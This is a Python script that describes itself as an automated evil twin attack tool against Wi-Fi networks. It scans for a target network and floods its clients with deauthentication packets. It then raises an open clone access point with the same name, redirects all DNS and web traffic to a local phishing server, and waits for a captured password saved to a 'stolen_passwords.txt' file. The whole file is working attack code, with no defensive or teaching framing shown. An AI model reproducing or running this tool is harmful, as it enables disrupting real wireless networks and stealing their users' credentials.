import os
import sys
import subprocess
import time
import signal
import glob

# Configuration
INTERFACE = "wlp0s20f3"
FAKE_IFACE = "ap0"
GATEWAY = "10.0.0.1"

# Colors
RED = "\033[91m"
GREEN = "\033[92m"
YELLOW = "\033[93m"
RESET = "\033[0m"

def run(cmd):
    return subprocess.run(cmd, shell=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True)

def cleanup(sig=None, frame=None):
    print(f"\n{YELLOW}[!] Cleaning up...{RESET}")
    run(f"sudo pkill -f 'hostapd'")
    run(f"sudo pkill -f 'dnsmasq'")
    run(f"sudo pkill -f 'python3 trap_server.py'")
    run(f"sudo pkill -f 'aireplay-ng'")
    run(f"sudo iw dev {FAKE_IFACE} del 2>/dev/null")
    run("sudo iptables --flush")
    run("sudo iptables -t nat --flush")
    run("sudo systemctl restart NetworkManager")
    print(f"{GREEN}[+] Done. System restored.{RESET}")
    sys.exit(0)

signal.signal(signal.SIGINT, cleanup)

def scan_for_targets(interface):
    print(f"\n{YELLOW}[STEP 1] Scanning for Networks...{RESET}")
    print(f"Press {RED}Ctrl+C{RESET} once you see your target network.")
    time.sleep(2)
    
    # Use a predictable monitor interface name
    mon_iface = "scan_mon"
    
    # Kill processes that might interfere with monitor mode
    print(f"[*] Preparing wireless interface...")
    run("sudo airmon-ng check kill")
    time.sleep(1)
    
    # Clean up any existing monitor interface
    run(f"sudo iw dev {mon_iface} del 2>/dev/null")
    
    # Create monitor interface using iw (more reliable than airmon-ng)
    res = run(f"sudo iw dev {interface} interface add {mon_iface} type monitor")
    if res.returncode != 0:
        print(f"{RED}[-] Failed to create monitor interface: {res.stderr}{RESET}")
        print(f"{YELLOW}[*] Trying airmon-ng as fallback...{RESET}")
        run(f"sudo airmon-ng start {interface}")
        # Check what interface was created
        check = run("iw dev")
        if f"{interface}mon" in check.stdout:
            mon_iface = f"{interface}mon"
        elif "wlan0mon" in check.stdout:
            mon_iface = "wlan0mon"
        elif "mon0" in check.stdout:
            mon_iface = "mon0"
        else:
            print(f"{RED}[-] Could not find any monitor interface!{RESET}")
            return None, None, None
    
    # Bring the interface up
    run(f"sudo ip link set {mon_iface} up")
    
    # Verify interface exists
    check = run(f"ip link show {mon_iface}")
    if mon_iface not in check.stdout:
        print(f"{RED}[-] Monitor interface {mon_iface} does not exist!{RESET}")
        return None, None, None
    
    print(f"{GREEN}[+] Monitor interface {mon_iface} ready{RESET}")
    
    # Clean up old scan files (ALL airodump output types)
    run("rm -f discovery_log-*.csv discovery_log-*.cap discovery_log-*.kismet.csv discovery_log-*.kismet.netxml discovery_log-*.log.csv 2>/dev/null")
    
    # Run scan 
    try:
        subprocess.run(f"sudo airodump-ng --write-interval 1 --write discovery_log {mon_iface}", shell=True)
    except KeyboardInterrupt:
        print(f"\n[*] Scan paused. Analyzing results...")
    
    # Process results even if Ctrl+C was hit inside subprocess.run
    networks = []
    
    # Find the main CSV file (NOT .log.csv or .kismet.csv - those have different formats)
    all_csv = glob.glob("discovery_log-*.csv")
    # Filter to only get the main CSV: discovery_log-XX.csv (exactly that pattern)
    csv_files = [f for f in all_csv if f.count('.') == 1]  # Only one dot = "name.csv"
    csv_files = sorted(csv_files)
    csv_file = csv_files[-1] if csv_files else None  # Use the most recent one
    
    try:
        if csv_file and os.path.exists(csv_file):
            print(f"[*] Reading scan results from {csv_file}...")
            with open(csv_file, "r") as f:
                content = f.read()
                if "BSSID" in content and "ESSID" in content:
                    lines = content.split("\n")
                    header_found = False
                    for line in lines:
                        if "BSSID" in line and "ESSID" in line:
                            header_found = True
                            continue
                        if header_found:
                            if not line.strip() or "Station" in line:
                                break
                            parts = [p.strip() for p in line.split(",")]
                            if len(parts) > 13 and parts[0]:
                                # part 0 is BSSID, part 3 is channel, part 13 is ESSID
                                networks.append({"bssid": parts[0], "ch": parts[3], "essid": parts[13]})
    except Exception as e:
        print(f"{RED}[-] Error reading logs: {e}{RESET}")
    
    # Clean up the scan monitor interface
    run(f"sudo iw dev {mon_iface} del 2>/dev/null")
    
    if not networks:
        print(f"{RED}[-] No networks found in the scan list.{RESET}")
        return None, None, None

    print(f"\n{GREEN}--- Select Target Network ---{RESET}")
    for idx, net in enumerate(networks):
        print(f"  {idx}) {net['essid'].ljust(20)} | {net['bssid']} | CH: {net['ch']}")
    
    try:
        prompt = f"\nEnter Index (0-{len(networks)-1}): "
        choice = int(input(prompt))
        target = networks[choice]
        return target['essid'], target['bssid'], target['ch']
    except (ValueError, IndexError):
        print(f"{RED}[-] Invalid selection.{RESET}")
        return None, None, None

def clear_ports():
    print(f"[*] Clearing ports 53 and 80 (being aggressive)...")
    # Stop services that hog ports
    run("sudo systemctl stop systemd-resolved 2>/dev/null")
    run("sudo systemctl stop dnsmasq 2>/dev/null")
    run("sudo systemctl stop apache2 2>/dev/null")
    run("sudo systemctl stop nginx 2>/dev/null")
    
    # Kill any lingering processes on 53 or 80
    run("sudo fuser -k 53/udp 2>/dev/null")
    run("sudo fuser -k 53/tcp 2>/dev/null")
    run("sudo fuser -k 80/tcp 2>/dev/null")
    
    # Wait for OS to release the sockets
    time.sleep(2)

def start_attack():
    if os.getuid() != 0:
        print(f"{RED}[-] Error: Run as sudo!{RESET}")
        return

    # Clear everything before starting
    clear_ports()

    print(f"{GREEN}==========================================")
    print("   AUTOMATED EVIL TWIN ATTACK TOOL   ")
    print(f"=========================================={RESET}")
    
    # Step 1: Scan and Select
    target_essid, target_bssid, target_channel = scan_for_targets(INTERFACE)
    if not target_essid:
        print(f"{RED}[-] Selection failed.{RESET}")
        return

    print(f"\n{GREEN}[STEP 2] Launching Attack on '{target_essid}'...{RESET}")

    # === PRE-ATTACK DEAUTH BURST ===
    # Since single WiFi cards can't do AP + Monitor simultaneously,
    # we run an aggressive deauth burst FIRST to kick users off the real network,
    # then quickly start our Evil Twin AP hoping they reconnect to us.
    print(f"\n{YELLOW}[*] Phase 1: Pre-Attack Deauth Burst (kicking users off real network)...{RESET}")
    
    # Create monitor interface for deauth
    run("sudo iw dev deauth_mon del 2>/dev/null")
    res = run(f"sudo iw dev {INTERFACE} interface add deauth_mon type monitor")
    if res.returncode == 0:
        run("sudo ip link set deauth_mon up")
        # Set channel
        run(f"sudo iwconfig deauth_mon channel {target_channel}")
        run(f"sudo iw dev deauth_mon set channel {target_channel}")
        time.sleep(1)
        
        print(f"[*] Sending deauth burst on channel {target_channel} for 15 seconds...")
        print(f"[*] Target: {target_bssid} ({target_essid})")
        
        # Run aggressive deauth for 15 seconds
        deauth_count = 0
        start_time = time.time()
        while time.time() - start_time < 15:
            result = run(f"sudo aireplay-ng --deauth 10 -a {target_bssid} deauth_mon")
            if "Sending DeAuth" in result.stdout:
                deauth_count += 1
                print(f"\r{GREEN}[+] Deauth burst {deauth_count} sent...{RESET}", end="")
            else:
                print(f"\r{YELLOW}[*] Sending deauth packets...{RESET}", end="")
            time.sleep(0.5)
        
        print(f"\n{GREEN}[+] Deauth burst complete! Users should be disconnected.{RESET}")
        
        # Clean up deauth interface
        run("sudo iw dev deauth_mon del")
    else:
        print(f"{YELLOW}[!] Could not create deauth interface - skipping pre-attack burst{RESET}")
    
    print(f"\n{YELLOW}[*] Phase 2: Starting Evil Twin AP immediately...{RESET}")
    time.sleep(1)  # Brief pause
    
    # === NOW START THE EVIL TWIN AP ===
    # 1. Create Virtual Interface
    print(f"[*] Creating virtual interface {FAKE_IFACE}...")
    run(f"sudo iw dev {FAKE_IFACE} del 2>/dev/null") # Clean old
    res = run(f"sudo iw dev {INTERFACE} interface add {FAKE_IFACE} type __ap")
    if res.returncode != 0:
        print(f"{RED}[-] Failed to create virtual interface. Your card might not support it.{RESET}")
        print(f"[*] Fallback: Trying to use hardware directly...")
        # If virtualization fails, we have to use the physical interface
        # But this stops us from kicking while the AP is up.
        # For now, let's just abort so the user knows.
        return

    # Check if it actually exists now
    check = run(f"ip link show {FAKE_IFACE}")
    if FAKE_IFACE not in check.stdout:
        print(f"{RED}[-] Interface {FAKE_IFACE} creation failed unexpectedly.{RESET}")
        return

    # Bring it up and set IP
    run(f"sudo ip link set {FAKE_IFACE} up")
    run(f"sudo ifconfig {FAKE_IFACE} {GATEWAY} netmask 255.255.255.0")
    time.sleep(1) # Settle time

    # 2. Configure DNS and DHCP (dnsmasq)
    # binding only to FAKE_IFACE prevents clashes with main network
    dns_conf = f"""
interface={FAKE_IFACE}
bind-interfaces
dhcp-range=10.0.0.10,10.0.0.100,8h
dhcp-option=3,10.0.0.1
dhcp-option=6,10.0.0.1
address=/#/10.0.0.1
"""
    with open("dnsmasq.conf", "w") as f: f.write(dns_conf)

    # 3. Configure Fake Access Point (hostapd)
    hostapd_conf = f"""
interface={FAKE_IFACE}
driver=nl80211
ssid={target_essid}
hw_mode=g
channel={target_channel}
auth_algs=1
wpa=0
"""
    with open("hostapd.conf", "w") as f: f.write(hostapd_conf)

    # 4. Set up IP Tables
    run("sudo sysctl -w net.ipv4.ip_forward=1")
    run("sudo iptables --flush")
    run("sudo iptables -t nat --flush")
    run(f"sudo iptables -t nat -A PREROUTING -i {FAKE_IFACE} -p tcp --dport 80 -j DNAT --to-destination 10.0.0.1:80")
    run(f"sudo iptables -t nat -A PREROUTING -i {FAKE_IFACE} -p tcp --dport 443 -j DNAT --to-destination 10.0.0.1:80")

    # 5. Launch Servers (The "Pro" Sequence)
    print(f"[*] Starting Access Point (hostapd)...")
    subprocess.Popen(f"sudo hostapd hostapd.conf", shell=True, stdout=subprocess.DEVNULL)
    
    # LOOP: Wait for hostapd to actually bring the interface to MASTER mode
    print("[*] Waiting for hardware to initialize [", end="", flush=True)
    for _ in range(10):
        time.sleep(1)
        print(".", end="", flush=True)
        # Check if hostapd successfully claimed the device
        check = run(f"iw dev {FAKE_IFACE} info")
        if "type AP" in check.stdout:
            break
    print("] Ready!")

    # Now that AP is active, assign the IP
    print(f"[*] Assigning gateway IP {GATEWAY} to {FAKE_IFACE}...")
    run(f"sudo ifconfig {FAKE_IFACE} {GATEWAY} netmask 255.255.255.0")
    run(f"sudo ip link set {FAKE_IFACE} up")

    # Start DHCP/DNS (dnsmasq) after IP is stable
    print(f"[*] Starting DHCP/DNS server...")
    run("sudo pkill dnsmasq") # kill any ghost ones
    subprocess.Popen(f"sudo dnsmasq -C dnsmasq.conf -d", shell=True, stdout=subprocess.DEVNULL)
    
    # Start the phishing page
    print(f"[*] Starting Phishing Server...")
    subprocess.Popen(f"sudo python3 trap_server.py", shell=True)
    
    print(f"\n{YELLOW}[!] EVIL TWIN ACTIVE: {target_essid}{RESET}")
    print(f"[*] Waiting for victim to connect...")
    
    # 6. The Kick (Deauth)
    print(f"[*] Starting 'The Kick' on Channel {target_channel}...")
    run("sudo iw dev mon0 del 2>/dev/null")
    res = run(f"sudo iw dev {INTERFACE} interface add mon0 type monitor")
    deauth_enabled = True
    if res.returncode != 0:
        print(f"{RED}[-] Failed to create mon0 monitor interface: {res.stderr}{RESET}")
        print(f"{YELLOW}[!] Deauth will NOT work. Your card may not support simultaneous AP + Monitor mode.{RESET}")
        print(f"{YELLOW}[!] Continuing WITHOUT deauth - victims must switch manually.{RESET}")
        deauth_enabled = False
    else:
        run(f"sudo ip link set mon0 up")
        # CRITICAL: Set the monitor interface to the target channel!
        res = run(f"sudo iwconfig mon0 channel {target_channel}")
        if res.returncode != 0:
            # Some drivers prefer iw instead of iwconfig
            run(f"sudo iw dev mon0 set channel {target_channel}")
        time.sleep(1)  # Let the channel switch settle
        
        # Test packet injection capability
        print(f"[*] Testing packet injection on mon0...")
        test = run(f"sudo aireplay-ng --test mon0")
        if "Injection is working" in test.stdout:
            print(f"{GREEN}[+] Injection test PASSED{RESET}")
        else:
            print(f"{YELLOW}[!] Injection test inconclusive. Output:{RESET}")
            print(f"    stdout: {test.stdout[:200] if test.stdout else '(empty)'}")
            print(f"    stderr: {test.stderr[:200] if test.stderr else '(empty)'}")
        
        print(f"{GREEN}[+] Monitor interface mon0 ready on channel {target_channel}{RESET}")
    
    try:
        while True:
            if deauth_enabled:
                # We kick in short bursts
                deauth_result = run(f"sudo aireplay-ng --deauth 5 -a {target_bssid} mon0")
                # aireplay-ng often writes to stdout, not stderr
                output = deauth_result.stdout + deauth_result.stderr
                if "Sending DeAuth" in output or "packets" in output.lower():
                    print(f"{GREEN}[*] Deauth packets sent to {target_bssid}{RESET}", end="\r")
                elif deauth_result.returncode != 0 or "failed" in output.lower() or "error" in output.lower():
                    print(f"\n{RED}[-] Deauth issue: {output.strip()[:100]}{RESET}")
            
            print(f"[*] Attack Active... (Waiting for password)", end="\r")
            
            if os.path.exists("stolen_passwords.txt"):
                with open("stolen_passwords.txt", "r") as f:
                    print(f"\n\n{GREEN}[!!!] PASSWORD CAPTURED!{RESET}")
                    print(f"{GREEN}>> {f.readlines()[-1].strip()}{RESET}\n")
                    break
            time.sleep(1)
    except KeyboardInterrupt:
        cleanup()
    finally:
        run("sudo iw dev mon0 del 2>/dev/null")

    cleanup()

if __name__ == "__main__":
    start_attack()
